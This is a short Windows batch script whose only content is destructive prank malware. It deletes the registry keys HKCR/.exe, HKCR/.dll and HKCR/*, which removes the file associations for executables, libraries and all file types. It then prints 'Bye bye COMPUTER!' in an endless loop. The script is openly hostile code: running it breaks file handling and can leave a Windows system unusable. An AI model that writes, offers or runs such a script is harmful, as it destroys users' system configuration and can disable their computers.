@ECHO OFF
START reg delete HKCR/.exe
START reg delete HKCR/.dll
START reg delete HKCR/*
:MESSAGE
ECHO Bye bye COMPUTER!
GOTO MESSAGE
